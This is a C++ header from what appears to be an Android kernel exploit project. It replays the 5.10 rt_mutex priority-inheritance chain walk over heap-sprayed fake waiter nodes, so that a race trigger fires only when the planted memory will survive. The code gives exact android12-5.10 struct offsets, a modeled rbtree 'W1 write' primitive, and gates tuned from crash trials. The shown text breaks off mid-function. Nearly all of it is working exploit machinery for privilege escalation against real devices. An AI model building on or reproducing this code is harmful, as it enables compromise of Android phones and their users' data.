// pass6.9 (DIAGNOSIS14): walk-replay - a deterministic replay of the REAL
// android12-5.10 rt_mutex_adjust_prio_chain (/tmp/glk-src/aosp510/kernel/
// locking/rtmutex.c) over a memory model built from the gl-trace's planted
// pointers + HEXMAP page bytes + the kernel-image range.
//
// Memory model classes (per address):
//   Bytes   - our spray/deposit bytes (contents known). Following a pointer
//             loaded from here is safe: we control the continuation.
//   Image   - kernel image range (readable, contents unknown-but-fixed).
//             A load is "image"; a dereference that then indexes FURTHER into
//             that value is UNSAFE (image-indexed) - we cannot predict where an
//             image pointer (task->sched_class, etc.) points.
//   Unknown - anything else. A load is UNSAFE (unknown).
//   User    - a user-space address. A load is UNSAFE (user).
//
// Every load is an explicit step with an rtmutex.c source-line citation. The
// first load that is unsafe (or that follows an image-unknown value) is the
// finding. Verdict.safe == true => walk-safe.
//
// The model is ALLOCATION-FREE on the verdict path (const char* field/src/why;
// step recording is toggleable) so the SAME code runs inside the consumer's
// zero-syscall critical section as the on-device pre-fire gate (Part 3).
#ifndef GHOSTLOCK_RACE_WALK_REPLAY_HPP
#define GHOSTLOCK_RACE_WALK_REPLAY_HPP

#include <cstdint>
#include <cstring>

#include "memory/payload_builder.h"

namespace ghostlock::walkreplay {

    /* struct rt_mutex { wait_lock +0x00, waiters.rb_node +0x08,
     * waiters.rb_leftmost +0x10, owner +0x18 } (non-debug, 5.10). */
    inline constexpr std::size_t kLockWaitLock = 0x00;
    inline constexpr std::size_t kLockRoot = 0x08;
    inline constexpr std::size_t kLockLeftmost = 0x10;
    inline constexpr std::size_t kLockOwner = 0x18;

    /* struct rt_mutex_waiter { tree_entry +0x00 (__rb_parent_color +0x00,
     * rb_right +0x08, rb_left +0x10), pi_tree_entry +0x18, task +0x30,
     * lock +0x38, prio +0x40, deadline +0x48 }. */
    inline constexpr std::size_t kWParentColor = 0x00;
    inline constexpr std::size_t kWRight = 0x08;
    inline constexpr std::size_t kWLeft = 0x10;
    inline constexpr std::size_t kWTask = 0x30;
    inline constexpr std::size_t kWLock = 0x38;
    inline constexpr std::size_t kWPrio = 0x40;
    inline constexpr std::size_t kWDeadline = 0x48;

    /* struct task_struct offsets (android12-5.10 msm; the values the walk
     * dereferences). pi_lock/pi_blocked_on/prio from runtime_struct_offsets.h
     * defaults; sched_class near the top; state at 0x00. */
    inline constexpr std::size_t kTState = 0x00;
    inline constexpr std::size_t kTSchedClass = 0x18;
    inline constexpr std::size_t kTPrio = 0x94;
    inline constexpr std::size_t kTDlDeadline = 0xA8;
    inline constexpr std::size_t kTPiLock = 0x9EC;
    inline constexpr std::size_t kTPiBlockedOn = 0xA18;

    enum class Klass : std::uint8_t { Bytes, Image, Unknown, User, RealTask };
    enum class Prov : std::uint8_t {
        Known,      /* loaded from Bytes/RealTask (or a constant) - safe to follow */
        ImageVal,   /* loaded from Image - following is UNSAFE (image-indexed) */
        UnknownVal, /* loaded from Unknown - already unsafe */
        UserVal     /* loaded from User - already unsafe */
    };

    /* pass7.2 (DIAGNOSIS17): walk-phase tag. Main = the rt_mutex_adjust_prio_chain
     * body ([1]-[9] requeue walk, owner hop, enqueue descent, the top_waiter->task
     * hop). WakeContinuation = everything recorded inside wake_up_process() - the
     * rtmutex.c:703-704 wake fired by a leftmost insert: try_to_wake_up reads
     * p->state, locks p->pi_lock, follows p->sched_class and indexes
     * sched_class->enqueue_task. The tag lets predeposit_prio_veto downgrade
     * exactly that closure (ANY field, ANY why) on a baseline prio word, instead
     * of a single hard-coded signature - pass7.1's signature whitelist missed the
     * device shape (DIAGNOSIS17 §2: 12/12 arms died at wake_task->pi_lock). */
    enum class WalkPhase : std::uint8_t { Main, WakeContinuation };

    struct Loaded {
        std::uint64_t value = 0;
        Prov prov = Prov::Known;
        bool ok = true;
    };

    struct Step {
        const char *field;
        const char *src;
        std::uint64_t va;
        std::uint64_t val;
        const char *status;
    };

    struct Region {
        std::uint64_t lo = 0;
        std::uint64_t hi = 0;
        Klass k = Klass::Unknown;
        const std::uint8_t *bytes = nullptr; /* valid only for Bytes/RealTask */
        std::size_t len = 0;
    };

    /* A fixed-capacity memory model (no heap on the verdict path). Regions are
     * described by pointer+length into caller-owned buffers. */
    struct Mem {
        static constexpr std::size_t kMaxRegions = 12;
        static constexpr std::size_t kMaxSteps = 64;

        Region regions[kMaxRegions];
        std::size_t nregions = 0;
        Step steps[kMaxSteps];
        std::size_t nsteps = 0;
        bool record = true;      /* false => do not fill `steps` (on-device) */
        bool unsafe = false;
        WalkPhase phase = WalkPhase::Main; /* current recording phase (pass7.2) */
        const char *unsafe_field = nullptr;
        const char *unsafe_src = nullptr;
        const char *unsafe_why = nullptr;
        WalkPhase unsafe_phase = WalkPhase::Main; /* phase at the first finding */
        std::uint64_t unsafe_va = 0;
        std::uint64_t unsafe_val = 0;

        void add_region(std::uint64_t lo, std::uint64_t hi, Klass k,
                        const std::uint8_t *data, std::size_t n) {
            if (nregions >= kMaxRegions) return;
            regions[nregions++] = Region{lo, hi, k, data, n};
        }

        const Region *find(std::uint64_t va) const {
            /* Overlay semantics: the LAST matching region wins, so a small
             * Unknown region (a recycled lock header) can shadow a Bytes page. */
            const Region *hit = nullptr;
            for (std::size_t i = 0; i < nregions; i++)
                if (va >= regions[i].lo && va < regions[i].hi) hit = &regions[i];
            return hit;
        }

        void record_step(const char *field, const char *src, std::uint64_t va,
                         std::uint64_t val, const char *status,
                         const char *why) {
            if (record && nsteps < kMaxSteps)
                steps[nsteps++] = Step{field, src, va, val, status};
            if (why != nullptr && !unsafe) {
                unsafe = true;
                unsafe_field = field;
                unsafe_src = src;
                unsafe_why = why;
                unsafe_phase = phase;
                unsafe_va = va;
                unsafe_val = val;
            }
        }

        /* Load 8 bytes at base+off where `base` has provenance `bp`. */
        Loaded load(std::uint64_t base, Prov bp, std::int64_t off,
                    const char *field, const char *src) {
            const std::uint64_t va =
                    base + static_cast<std::uint64_t>(off < 0 ? -off : off);
            if (bp == Prov::ImageVal) {
                record_step(field, src, va, 0, "unsafe:image-indexed",
                            "image-indexed");
                return {0, Prov::ImageVal, false};
            }
            if (bp == Prov::UnknownVal || bp == Prov::UserVal) {
                record_step(field, src, va, 0, "unsafe:unknown", "unknown");
                return {0, bp, false};
            }
            const Region *r = find(va);
            if (!r) {
                if ((va >> 48) == 0) {
                    record_step(field, src, va, 0, "unsafe:user", "user");
                    return {0, Prov::UserVal, false};
                }
                record_step(field, src, va, 0, "unsafe:unknown", "unknown");
                return {0, Prov::UnknownVal, false};
            }
            if (r->k == Klass::Unknown || r->k == Klass::User) {
                record_step(field, src, va, 0,
                            r->k == Klass::User ? "unsafe:user" : "unsafe:unknown",
                            r->k == Klass::User ? "user" : "unknown");
                return {0,
                        r->k == Klass::User ? Prov::UserVal : Prov::UnknownVal,
                        false};
            }
            if (r->k == Klass::Image) {
                record_step(field, src, va, 0, "image", nullptr);
                return {0, Prov::ImageVal, true};
            }
            std::uint64_t v = 0;
            const std::uint64_t rel = va - r->lo;
            if (r->bytes && rel + 8 <= r->len) std::memcpy(&v, r->bytes + rel, 8);
            record_step(field, src, va, v, "ok", nullptr);
            return {v, Prov::Known, true};
        }

        bool store(std::uint64_t va, std::uint64_t val, const char *field,
                   const char *src) {
            Region *r = nullptr;
            for (std::size_t i = 0; i < nregions; i++)
                if (va >= regions[i].lo && va < regions[i].hi) { r = &regions[i]; break; }
            if (!r) {
                if ((va >> 48) == 0) {
                    record_step(field, src, va, val, "unsafe:user", "user");
                    return false;
                }
                record_step(field, src, va, val, "unsafe:unknown", "unknown");
                return false;
            }
            if (r->k == Klass::Unknown || r->k == Klass::User) {
                record_step(field, src, va, val,
                            r->k == Klass::User ? "unsafe:user" : "unsafe:unknown",
                            r->k == Klass::User ? "user" : "unknown");
                return false;
            }
            if (r->k == Klass::Image) {
                record_step(field, src, va, val, "ok", nullptr); /* W1 goal */
                return true;
            }
            const std::uint64_t rel = va - r->lo;
            if (r->bytes && rel + 8 <= r->len)
                std::memcpy(const_cast<std::uint8_t *>(r->bytes) + rel, &val, 8);
            record_step(field, src, va, val, "ok", nullptr);
            return true;
        }
    };

    inline std::uint64_t rb_parent(std::uint64_t pc) { return pc & ~3ULL; }

    /* __rb_erase_augmented case-2 (node has only a left child) - the W1 write.
     * rbtree_augmented.h:198-290. */
    inline void rb_erase_case2(Mem &m, std::uint64_t node, std::uint64_t root,
                               const char *src) {
        Loaded np = m.load(node, Prov::Known, kWParentColor,
                           "tree_entry.__rb_parent_color", src);
        Loaded nr = m.load(node, Prov::Known, kWRight, "tree_entry.rb_right", src);
        Loaded nl = m.load(node, Prov::Known, kWLeft, "tree_entry.rb_left", src);
        const std::uint64_t child = nr.value;
        const std::uint64_t tmp = nl.value;
        const std::uint64_t pc = np.value;
        if (tmp != 0 && child == 0) {
            m.store(tmp, pc, "W1:tmp->__rb_parent_color", src);
            const std::uint64_t parent = rb_parent(pc);
            if (parent != 0) {
                Loaded pl = m.load(parent, np.prov, 0x10, "parent->rb_left", src);
                if (pl.ok && pl.value == node)
                    m.store(parent + 0x10, tmp, "parent->rb_left", src);
                else
                    m.store(parent + 0x08, tmp, "parent->rb_right", src);
            } else {
                m.store(root, tmp, "root->rb_node", src);
            }
        }
    }

    /* rt_mutex_top_waiter (rtmutex_common.h:53-62). Empty cache => NULL. */
    inline Loaded rt_mutex_top_waiter(Mem &m, std::uint64_t lock,
                                      const char *src) {
        Loaded lm = m.load(lock, Prov::Known, kLockLeftmost,
                           "lock->waiters.rb_leftmost", src);
        if (!lm.ok || lm.value == 0) return {0, Prov::Known, true};
        Loaded wl = m.load(lm.value, lm.prov, kWLock, "top_waiter->lock", src);
        return {lm.value, lm.prov, lm.ok && wl.ok};
    }

    /* rt_mutex_enqueue (rtmutex.c:272-292). Returns true iff the requeued
     * waiter landed as the NEW rb_leftmost (=> the [703] wake fires). */
    inline bool rt_mutex_enqueue(Mem &m, std::uint64_t lock,
                                 std::uint64_t waiter, std::uint64_t waiter_prio,
                                 const char *src) {
        Loaded link = m.load(lock, Prov::Known, kLockRoot,
                             "lock->waiters.rb_node", src);
        std::uint64_t parent = 0;
        std::uint64_t cur = link.value;
        Prov curp = link.prov;
        bool leftmost = true;
        int guard = 0;
        while (cur != 0 && guard++ < 8) {
            parent = cur;
            Loaded ep = m.load(cur, curp, kWPrio, "entry->prio", src);
            if (!ep.ok) return leftmost;
            if (static_cast<std::int32_t>(waiter_prio) <
                static_cast<std::int32_t>(ep.value)) {
                Loaded el = m.load(cur, curp, kWLeft, "parent->rb_left", src);
                cur = el.value; curp = el.prov;
            } else {
                Loaded er = m.load(cur, curp, kWRight, "parent->rb_right", src);
                cur = er.value; curp = er.prov;
                leftmost = false;
            }
        }
        m.store(waiter + kWParentColor, parent, "waiter->tree_entry.parent", src);
        m.store(waiter + kWRight, 0, "waiter->tree_entry.rb_right", src);
        m.store(waiter + kWLeft, 0, "waiter->tree_entry.rb_left", src);
        if (leftmost) m.store(lock + kLockLeftmost, waiter,
                              "lock->waiters.rb_leftmost", src);
        return leftmost;
    }

    /* try_to_wake_up / wake_up_process continuation (kernel/sched/core.c). The
     * walk calls wake_up_process(rt_mutex_top_waiter(lock)->task) at rtmutex.c:704.
     * try_to_wake_up reads p->state, locks p->pi_lock, then follows
     * p->sched_class->enqueue_task - a second-level image-indexed deref. */
    inline void wake_up_process(Mem &m, std::uint64_t p, Prov pp,
                                const char *src) {
        if (p == 0) return;
        Loaded st = m.load(p, pp, kTState, "wake_task->state", src);
        if (!st.ok) return;
        Loaded pl = m.load(p, pp, kTPiLock, "wake_task->pi_lock", src);
        if (!pl.ok) return;
        Loaded sc = m.load(p, pp, kTSchedClass, "wake_task->sched_class", src);
        if (!sc.ok) return;
        /* sched_class->enqueue_task - indexing further into an image-unknown
         * (or unknown) sched_class pointer is the terminal unsafe deref. */
        if (sc.prov == Prov::ImageVal) {
            m.record_step("sched_class->enqueue_task", src, sc.value + 0x00, 0,
                          "unsafe:image-indexed", "image-indexed");
        } else if (sc.prov == Prov::Known && sc.value != 0) {
            (void) m.load(sc.value, sc.prov, 0x00, "sched_class->enqueue_task", src);
        }
    }

    /* task_blocked_on_lock (rtmutex.c:380-383). */
    inline Loaded task_blocked_on_lock(Mem &m, std::uint64_t task, Prov tp,
                                       const char *src) {
        Loaded bo = m.load(task, tp, kTPiBlockedOn, "task->pi_blocked_on", src);
        if (!bo.ok || bo.value == 0) return {0, Prov::Known, true};
        Loaded lk = m.load(bo.value, bo.prov, kWLock, "pi_blocked_on->lock", src);
        return {lk.value, lk.prov, lk.ok};
    }

    struct Verdict {
        bool safe = true;
        const char *field = nullptr;
        const char *src = nullptr;
        const char *why = nullptr;
        std::uint64_t va = 0;
        std::uint64_t val = 0;
        std::size_t nsteps = 0;
        /* pass7.2 (DIAGNOSIS17): which walk path recorded the finding -
         * Main (chain body / enqueue descent) or WakeContinuation (the
         * rtmutex.c:703-704 wake closure). Only meaningful when !safe. */
        WalkPhase phase = WalkPhase::Main;
    };

    /* Replay rt_mutex_adjust_prio_chain (rtmutex.c:448-794) + entry
     * rt_mutex_adjust_pi (1130-1151) for the requeue-trigger path. Models the
     * [1]-[9] requeue walk AND the [10]-[13] owner hop (owner != 0) AND the
     * goto-again continuation. `top_task` == task (RT_MUTEX_MIN_CHAINWALK). */
    inline Verdict replay(Mem &m, std::uint64_t task, std::uint64_t top_task) {
        const char *s1136 = "rtmutex.c:1136";
        const char *s1138 = "rtmutex.c:1138";
        const char *s537 = "rtmutex.c:537";
        const char *s579 = "rtmutex.c:579";
        const char *s600 = "rtmutex.c:600";
        const char *s660 = "rtmutex.c:660";
        const char *s663 = "rtmutex.c:663";
        const char *s681 = "rtmutex.c:681";
        const char *s682 = "rtmutex.c:682";
        const char *s684 = "rtmutex.c:684";
        const char *s697 = "rtmutex.c:697";
        const char *s703 = "rtmutex.c:703";
        const char *s704 = "rtmutex.c:704";
        const char *s711 = "rtmutex.c:711";
        const char *s757 = "rtmutex.c:757";
        const char *s762 = "rtmutex.c:762";

        const auto finalize = [&m]() {
            Verdict r;
            r.nsteps = m.nsteps;
            if (m.unsafe) {
                r.safe = false;
                r.field = m.unsafe_field;
                r.src = m.unsafe_src;
                r.why = m.unsafe_why;
                r.phase = m.unsafe_phase;
                r.va = m.unsafe_va;
                r.val = m.unsafe_val;
            }
            return r;
        };

        /* [entry] rt_mutex_adjust_pi. */
        Loaded pi_lock = m.load(task, Prov::Known, kTPiLock, "task->pi_lock", s1136);
        if (!pi_lock.ok) return finalize();
        Loaded bo = m.load(task, Prov::Known, kTPiBlockedOn, "task->pi_blocked_on", s1138);
        if (!bo.ok) return finalize();
        std::uint64_t waiter = bo.value;
        Prov waiter_prov = bo.prov;
        if (waiter == 0) return finalize(); /* early exit [3] */

        /* The walk body. Walks at most 2 chain iterations (the requeue path
         * plus one goto-again owner continuation). */
        std::uint64_t cur_task = task;
        Prov cur_task_prov = Prov::Known;
        int iter = 0;
        while (iter++ < 2) {
            /* [4] lock = waiter->lock */
            Loaded wl = m.load(waiter, waiter_prov, kWLock, "waiter->lock", s537);
            if (!wl.ok) return finalize();
            std::uint64_t lock = wl.value;
            Prov lock_prov = wl.prov;
            if (lock == 0) return finalize();
            /* [5] trylock lock->wait_lock */
            Loaded wlock = m.load(lock, lock_prov, kLockWaitLock, "lock->wait_lock", s579);
            if (!wlock.ok) return finalize();
            /* [6] EDEADLK */
            Loaded ow = m.load(lock, lock_prov, kLockOwner, "lock->owner", s600);
            if (!ow.ok) return finalize();
            if (ow.value == top_task) return finalize();
            /* [660] prerequeue_top_waiter */
            Loaded pre = rt_mutex_top_waiter(m, lock, s660);
            if (!pre.ok) return finalize();
            /* [663] rt_mutex_dequeue -> THE W1 WRITE */
            rb_erase_case2(m, waiter, lock + kLockRoot, s663);
            if (m.unsafe) return finalize();
            /* [681-682] waiter->prio = task->prio; waiter->deadline = task->dl.deadline */
            Loaded tp = m.load(cur_task, cur_task_prov, kTPrio, "task->prio", s681);
            if (!tp.ok) return finalize();
            Loaded td = m.load(cur_task, cur_task_prov, kTDlDeadline, "task->dl.deadline", s682);
            if (!td.ok) return finalize();
            m.store(waiter + kWPrio, tp.value, "waiter->prio", s681);
            m.store(waiter + kWDeadline, td.value, "waiter->deadline", s682);
            /* [684] rt_mutex_enqueue - returns leftmost-insert? */
            bool now_leftmost = rt_mutex_enqueue(m, lock, waiter, tp.value, s684);
            if (m.unsafe) return finalize();
            /* [9] if (!rt_mutex_owner(lock)) { wake-if-top-changed; exit } */
            Loaded ow2 = m.load(lock, lock_prov, kLockOwner, "lock->owner", s697);
            if (!ow2.ok) return finalize();
            if (ow2.value == 0) {
                Loaded post = rt_mutex_top_waiter(m, lock, s703);
                if (!post.ok) return finalize();
                if (pre.value != post.value && post.value != 0) {
                    /* wake_up_process(rt_mutex_top_waiter(lock)->task) */
                    Loaded wt = m.load(post.value, post.prov, kWTask,
                                       "top_waiter->task", s704);
                    if (!wt.ok) return finalize();
                    /* pass7.2 (DIAGNOSIS17): tag the WAKE CONTINUATION - every
                     * step recorded inside wake_up_process belongs to the
                     * rtmutex.c:703-704 try_to_wake_up chain, the closure
                     * predeposit_prio_veto downgrades as a whole on a baseline
                     * prio word. top_waiter->task above stays Main: it selects
                     * WHICH task gets woken; it is not part of the wake deref
                     * closure (DIAGNOSIS17 §3 boundary). */
                    m.phase = WalkPhase::WakeContinuation;
                    wake_up_process(m, wt.value, wt.prov, s704);
                    m.phase = WalkPhase::Main;
                    if (m.unsafe) return finalize();
                }
                (void) now_leftmost;
                return finalize(); /* return 0 */
            }
            /* [10]-[13] owner hop (owner != 0) -> goto again */
            std::uint64_t owner = ow2.value;
            Prov owner_prov = ow2.prov;
            Loaded opil = m.load(owner, owner_prov, kTPiLock, "owner->pi_lock", s711);
            if (!opil.ok) return finalize();
            /* [11] pi_waiters dequeue/enqueue + rt_mutex_adjust_prio */
            Loaded top = rt_mutex_top_waiter(m, lock, s762);
            if (!top.ok) return finalize();
            Loaded obl = task_blocked_on_lock(m, owner, owner_prov, s757);
            if (!obl.ok) return finalize();
            /* continue the chain (goto again) with the owner as the next task */
            cur_task = owner;
            cur_task_prov = owner_prov;
            waiter = (top.value != 0) ? top.value : waiter;
            if (obl.value == 0) return finalize(); /* no next_lock -> out_put_task */
        }
        return finalize();
    }

    /* ---- pass7.4 (DIAGNOSIS19 §5): [7] requeue-tree coherence --------------
     * The load-only replay model cannot see the header/node MISMATCH class:
     * when the lock header's waiters.rb_root.rb_node points at bytes other
     * than the node planted for the armed slot, every kernel-side load still
     * resolves inside readable sprayed bytes (the [663] dequeue and the [684]
     * enqueue descent follow whatever the root word says), so the plain replay
     * can come back SAFE while the kernel walks a tree whose root is NOT our
     * stamped node - the exact geometry trial 72's WALKGATE never checked (it
     * armed the legacy pair; DIAGNOSIS19 §2.2). The gate identity IS the stamp
     * contract: rt_mutex_enqueue descends from lock->waiters.rb_node, so the
     * root word must equal the stamped node VA produced by the planter's single
     * geometry authority (attack::slot_geometry). Fail closed otherwise. */
    struct RequeueCoherence {
        bool coherent = false;
        const char *why = nullptr; /* non-null only when !coherent */
    };

    /* Pure verdict-layer check: header_root (the word read from the lock
     * header's +0x08) against stamped_node_va (the armed slot's planted node
     * VA). A zero/unknown stamped identity is NEVER coherent (fail closed). */
    [[nodiscard]] inline RequeueCoherence requeue_coherence(
            std::uint64_t header_root,
            std::uint64_t stamped_node_va) noexcept {
        if (stamped_node_va != 0 && header_root == stamped_node_va)
            return {true, nullptr};
        return {false, "header-node-mismatch"};
    }

    /* ---- pass8 (DIAGNOSIS20): the +0x38 readability contract --------------
     * Trial-74 oops decode: the fatal load is LDR x9,[x8,#0x38] - the
     * waiter->lock word (struct rt_mutex_waiter lock@0x38,
     * /tmp/glk-src/v510236_rtmutex_common.h:31) that rtmutex.c:537 compares
     * (chain-change check), :579 follows ([4] next lock) and that
     * rt_mutex_top_waiter's BUG_ON(w->lock == lock)
     * (v510236_rtmutex_common.h:60) loads for every top-waiter candidate. The
     * faulting base was a dangling/planted object whose +0x38 target was NOT a
     * readable owned page (slab-freelist-class garbage VA; the md_history
     * NULL-deref/garbage-VA family). The planter stamps every node's +0x38
     * with its own lock VA (memory/payload_builder.cpp build_rt_mutex_waiter_node
     * +0x38 store; support/util.cpp W0/slot plants), so the contract holds AT
     * PLANT TIME; what nothing checked before pass8 was that the word STILL
     * resolves inside the owned spray extent at FIRE time - a stamp-to-fire
     * recycle/overwrite leaves the walk following a foreign pointer. This pure
     * verdict layer makes the contract enforceable host-side and on-device:
     * the +0x38 target must be a nonzero VA inside [owned_lo, owned_hi) - the
     * sprayed chunk image the plant occupies. Fail closed: a zero target and
     * an unset/empty extent are NEVER ok. */
    struct Plus38Readability {
        bool ok = false;
        const char *why = nullptr; /* non-null only when !ok */
    };

    [[nodiscard]] inline Plus38Readability plus38_readability(
            std::uint64_t plus38_target,
            std::uint64_t owned_lo, std::uint64_t owned_hi) noexcept {
        if (owned_hi <= owned_lo) return {false, "plus38-no-range"};
        if (plus38_target == 0) return {false, "plus38-null"};
        if (plus38_target < owned_lo || plus38_target >= owned_hi)
            return {false, "plus38-outside-owned"};
        return {true, nullptr};
    }

    /* ---- Part 3: on-device pre-fire gate ---------------------------------
     * A compact, allocation-free wrapper that runs the SAME replay() over the
     * ACTUAL bytes the walk will read (the deposit words + planted pointers),
     * inside the consumer's zero-syscall critical section. Returns the verdict;
     * the caller ABORTS the sched_setattr fire when !safe. The reconstruction
     * is a bounded set of known offsets - no syscalls, no heap on the verdict
     * path (only caller-owned byte buffers are referenced). */
    struct GateIn {
        std::uint64_t task_va;          /* the sched_setattr trigger target */
        std::uint64_t stack_waiter_va;  /* the deposited stack waiter */
        std::uint64_t lock_va;          /* the armed lock slot */
        std::uint64_t node_va;          /* the armed sentinel node */
        std::uint64_t in0_va;           /* the W1 relink value node (page+0x100) */
        std::uint64_t img_base, img_end;
        /* actual lock-header words (from the deposit/re-read) */
        std::uint64_t lock_wait_lock, lock_root, lock_leftmost, lock_owner;
        /* actual sentinel-node words */
        std::uint64_t node_pc, node_right, node_left, node_task, node_lock,
            node_prio;
        /* actual stack-waiter (deposit) words */
        std::uint64_t sw_pc, sw_right, sw_left, sw_task, sw_lock, sw_prio;
        std::int32_t task_prio;
        /* pass8 (DIAGNOSIS20): the owned spray extent [lo, hi) that the walked
         * node's +0x38 (lock) target must land in. Both device gates inject it
         * from heap.current.base + attack::kPayloadChunkSize; an unset/empty
         * extent fails closed (plus38_readability). */
        std::uint64_t owned_lo, owned_hi;
    };

    inline Verdict walk_gate(const GateIn &in) {
        std::uint8_t lockb[0x20], nodeb[0x50], swb[0x50], in0b[0x20], rtb[0xB00],
            imgb[16];
        std::memset(lockb, 0, sizeof(lockb));
        std::memset(nodeb, 0, sizeof(nodeb));
        std::memset(swb, 0, sizeof(swb));
        std::memset(in0b, 0, sizeof(in0b));
        std::memset(rtb, 0, sizeof(rtb));
        std::memset(imgb, 0, sizeof(imgb));
        auto st64 = [](std::uint8_t *b, std::size_t off, std::uint64_t v) {
            std::memcpy(b + off, &v, 8);
        };
        st64(lockb, kLockWaitLock, in.lock_wait_lock);
        st64(lockb, kLockRoot, in.lock_root);
        st64(lockb, kLockLeftmost, in.lock_leftmost);
        st64(lockb, kLockOwner, in.lock_owner);
        st64(nodeb, kWParentColor, in.node_pc);
        st64(nodeb, kWRight, in.node_right);
        st64(nodeb, kWLeft, in.node_left);
        st64(nodeb, 0x18, in.node_va + 0x18);
        st64(nodeb, kWTask, in.node_task);
        st64(nodeb, kWLock, in.node_lock);
        st64(nodeb, kWPrio, in.node_prio);
        st64(nodeb, kWDeadline, 0);
        st64(swb, kWParentColor, in.sw_pc);
        st64(swb, kWRight, in.sw_right);
        st64(swb, kWLeft, in.sw_left);
        st64(swb, 0x18, in.stack_waiter_va + 0x18);
        st64(swb, kWTask, in.sw_task);
        st64(swb, kWLock, in.sw_lock);
        st64(swb, kWPrio, in.sw_prio);
        st64(swb, kWDeadline, 0);
        st64(rtb, kTPiBlockedOn, in.stack_waiter_va);
        st64(rtb, kTPrio, static_cast<std::uint64_t>(in.task_prio));
        st64(rtb, kTDlDeadline, 0);
        st64(rtb, kTPiLock, 0);

        Mem m;
        m.record = false; /* no step buffer: zero-syscall, zero-alloc verdict */
        m.add_region(in.lock_va, in.lock_va + 0x20, Klass::Bytes, lockb,
                     sizeof(lockb));
        m.add_region(in.node_va, in.node_va + 0x50, Klass::Bytes, nodeb,
                     sizeof(nodeb));
        m.add_region(in.stack_waiter_va, in.stack_waiter_va + 0x50,
                     Klass::Bytes, swb, sizeof(swb));
        m.add_region(in.in0_va, in.in0_va + 0x20, Klass::Bytes, in0b,
                     sizeof(in0b));
        m.add_region(in.task_va, in.task_va + 0xB00, Klass::RealTask, rtb,
                     sizeof(rtb));
        m.add_region(in.img_base, in.img_end, Klass::Image, imgb, sizeof(imgb));
        Verdict rv = replay(m, in.task_va, in.task_va);
        /* pass7.4 (DIAGNOSIS19 §5): upgrade a CLEAN walk whose header root
         * does not point at the stamped node - the mismatch class the
         * load-only model cannot see (a foreign-but-readable root replays
         * SAFE while the kernel's [663]/[684] tree operations descend through
         * bytes that are NOT our plant). Fires only when the replay itself is
         * safe: an unsafe replay already carries its own (more specific)
         * finding, e.g. the enqueue-descent load failure. Main phase => the
         * predeposit veto rule stands it on ANY prio word. */
        if (rv.safe) {
            const RequeueCoherence rc =
                    requeue_coherence(in.lock_root, in.node_va);
            if (!rc.coherent) {
                rv.safe = false;
                rv.field = "lock->waiters.rb_node";
                rv.src = "rtmutex.c:684";
                rv.why = rc.why;
                rv.phase = WalkPhase::Main;
                rv.va = in.lock_root;
                rv.val = in.node_va; /* the expected stamp */
            }
        }
        /* pass8 (DIAGNOSIS20): upgrade a CLEAN walk whose planted node's +0x38
         * (lock) word no longer resolves inside the owned spray extent - the
         * trial-74 fault class (LDR x9,[x8,#0x38] on a dangling/planted base).
         * The load-only replay cannot see it either: with rb_leftmost=0 the
         * top_waiter BUG_ON(w->lock==lock) load never runs in the model, and
         * the chain waiter's own ->lock comes from the modeled stack words -
         * so a foreign +0x38 target replays SAFE while the kernel follows it.
         * Same additive rule as the coherence guard above: fires only on a
         * still-safe walk (an unsafe replay keeps its more specific finding);
         * Main phase => the predeposit veto stands it on ANY prio word. */
        if (rv.safe) {
            const Plus38Readability p38 =
                    plus38_readability(in.node_lock, in.owned_lo,
                                       in.owned_hi);
            if (!p38.ok) {
                rv.safe = false;
                rv.field = "owner+0x38";
                rv.src = "prewalk";
                rv.why = p38.why;
                rv.phase = WalkPhase::Main;
                rv.va = in.node_va + kWLock; /* the +0x38 word's address */
                rv.val = in.node_lock;       /* the target it names */
            }
        }
        return rv;
    }

    /* ---- pass7.1 (DIAGNOSIS16): the pre-deposit prio-word rule -----------
     * The PRE-requeue gate (PiRace::run, threads.cpp) runs BEFORE the deposit
     * stashes the armed slot node, so its identity falls back to the legacy W0
     * waiter. The spray builder stamps that node's +0x40 prio word
     * deterministically with kernel::FAKE_WAITER_PRIO (140; support/util.cpp
     * put32 at W0_OFF + the profile prio offset / FAKE_WAITER_PI_TREE_PRIO_OFF,
     * upper half zero in the zero-initialized buffer), while the DEPOSITED
     * slot node carries memory::kRtMutexSentinelPrio (0xFFFFFFFF). Both words
     * prove the page still carries OUR plant -> not hot -> proceed. Any OTHER
     * word can only come from a live kernel node (the S9 class; gl68/gl69 saw
     * varying prios such as 200) -> veto, fail closed. Trial 70 proved the raw
     * sentinel-equality clause vetoes EVERY arm on the constant template 0x8c
     * (14/14 distinct pages, 0 requeues) and stalls the exploit.
     *
     * kPredepositTemplatePrio is a LOCAL copy of kernel::FAKE_WAITER_PRIO:
     * kernel/constants.hpp pulls kernel/offset.h, which requires TARGET_CONFIG_H
     * that hermetic host TUs (walk_replay_test, no Makefile change) do not
     * define. threads.cpp static_asserts the agreement with the real kernel
     * constant, so any divergence fails the build (two-sided consistency). */
    inline constexpr std::uint64_t kPredepositTemplatePrio = 140;

    [[nodiscard]] inline bool predeposit_prio_baseline(
            std::uint64_t word) noexcept {
        return word == static_cast<std::uint64_t>(memory::kRtMutexSentinelPrio) ||
               word == kPredepositTemplatePrio;
    }

    /* One pre-deposit gate decision: true => VETO the arm. A non-baseline word
     * vetoes outright (hot node - keeps the S9-class power, including low-prio
     * hot nodes the enqueue sort alone would place right of the trigger). On a
     * baseline word the replay's WAKE CONTINUATION is downgraded as a WHOLE
     * PATH: every finding tagged WalkPhase::WakeContinuation - exactly the
     * fields recorded inside wake_up_process(), i.e. {wake_task->state,
     * wake_task->pi_lock, wake_task->sched_class, sched_class->enqueue_task}
     * with ANY why (load-failure, image-indexed, user) - proceeds. Rationale:
     * the deterministic template stamp (140) vs the device trigger prio (120 +
     * PSELECT_CONSUMER_NICE = 139) sorts the requeued waiter LEFT of the
     * template node, rb_leftmost moves onto the LIVE stack waiter and the
     * rtmutex.c:703-704 wake fires on it; dereferencing the template's own
     * task/lock pointers through that wake is a modeling artifact, NOT evidence
     * of a hot slot - on the live trigger task the same wake is the ordinary
     * PI propagation wake, and the S9 dangling/fake-pointer deref class needs
     * a HOT node arming leftmost. Trial 71 proved a single-signature whitelist
     * (pass7.1: only sched_class->enqueue_task/image-indexed, the HOST-modeled
     * shape where fill_gate parks the wake target inside the wide image window)
     * misses the DEVICE shape: the template carries REAL kernel-range task
     * pointers, so the wake walk dies at a LOAD - field=wake_task->pi_lock,
     * why=unknown - a different field+why, and vetoed 12/12 arms (stall).
     * Findings OUTSIDE the wake path (entry->prio, lock/tree/task provenance,
     * top_waiter->task, ...) stand and veto with their own field. */
    [[nodiscard]] inline bool predeposit_prio_veto(const Verdict &gv,
